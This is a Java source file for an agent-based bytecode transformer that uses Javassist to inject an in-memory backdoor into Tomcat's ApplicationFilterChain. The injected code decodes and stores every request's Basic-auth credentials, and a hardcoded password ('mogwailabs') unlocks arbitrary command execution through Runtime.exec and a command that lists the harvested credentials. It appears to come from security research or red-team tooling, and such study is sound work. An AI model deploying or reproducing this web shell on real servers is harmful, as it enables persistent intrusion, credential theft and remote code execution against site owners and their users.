package org.example;
import java.io.ByteArrayInputStream;
import java.lang.instrument.ClassFileTransformer;
import java.security.ProtectionDomain;
import javassist.*;

class BytecodeTransformer implements ClassFileTransformer {
    public byte[] transform(ClassLoader loader, String className, Class tClass, ProtectionDomain pd, byte[] byteCode) {
        String instrumentedClass = "org/apache/catalina/core/ApplicationFilterChain";
        if (className.equalsIgnoreCase(instrumentedClass)) {
            try {
                ClassPool classPool = ClassPool.getDefault();
                classPool.appendSystemPath();
                if(loader!=null){
                    classPool.appendClassPath(new LoaderClassPath(loader));
                }
                CtClass ctClass = classPool.makeClass(new ByteArrayInputStream(byteCode));
                CtMethod ctMethod = ctClass.getDeclaredMethod("internalDoFilter");
                String evilCode = "jakarta.servlet.http.HttpServletRequest request = $1;\n" +
                        "jakarta.servlet.http.HttpServletResponse response = $2;\n" +
                        "String pwd=request.getParameter(\"password\");\n" +
                        "String cmd=request.getParameter(\"cmd\");\n" +
                        "String result=\"\";\n" +
                        "try {\n" +
                        "   String auth = request.getHeader(\"authorization\");\n" +
                        "   if(auth!=null){\n" +
                        "       String b64 = auth.replaceFirst(\"^Basic\\\\s+\",\"\");\n" +
                        "       byte[] cleartext = java.util.Base64.getDecoder().decode(b64);\n" +
                        "       String creds = new String(cleartext, java.nio.charset.StandardCharsets.UTF_8);\n" +
                        "       if(!org.example.HeaderStore.HEADERS.contains(creds)){org.example.HeaderStore.HEADERS.add(creds);}\n" +
                        "   }\n" +
                        "   if (pwd!=null&&pwd.equals(\"mogwailabs\"))\n" +
                        "   {\n" +
                        "       if (cmd==null||cmd.equals(\"\"))\n" +
                        "       {\n" +
                        "           result=\"correct password! use the filter like this:\\n\\n'URL'?password=mogwailabs&cmd=whoami\\n# or, show harvested credentials\\n'URL'?password=mogwailabs&cmd=listPasswords\";\n" +
                        "       }\n" +
                        "       else\n" +
                        "       {\n" +
                        "           if(cmd.equals(\"listPasswords\")){\n" +
                        "               java.lang.StringBuilder sb = new java.lang.StringBuilder();\n" +
                        "               for (int i=0; i<org.example.HeaderStore.HEADERS.size();i++){\n" +
                        "                   Object item = org.example.HeaderStore.HEADERS.get(i);\n" +
                        "                   sb.append(String.valueOf(item)).append(\"\\n\");\n" +
                        "               }\n" +
                        "               result = sb.toString();\n" +
                        "           }\n" +
                        "       else{\n" +
                        "           Process p = Runtime.getRuntime().exec(cmd);\n" +
                        "           java.io.OutputStream os = p.getOutputStream();\n" +
                        "           java.io.InputStream in = p.getInputStream();\n" +
                        "           java.io.DataInputStream dis = new java.io.DataInputStream(in);\n" +
                        "           String disr = dis.readLine();\n" +
                        "           while (disr != null) {\n" +
                        "               result = result + disr + \"\\n\";\n" +
                        "               disr = dis.readLine();\n" +
                        "           }\n" +
                        "       }\n}\n" +
                        "       response.getWriter().print(result);\n" +
                        "       return;\n" +
                        "   }\n" +
                        "}\n" +
                        "catch(Exception e)\n" +
                        "   {\n" +
                        "   response.getWriter().print(e.getMessage());\n" +
                        "   return;\n" +
                        "}\n";
                ctMethod.insertBefore(evilCode);
                byteCode = ctClass.toBytecode();
                ctClass.detach();
                return byteCode;
            } catch (Throwable e) { e.printStackTrace(); }
        }
        return byteCode;
    }
}
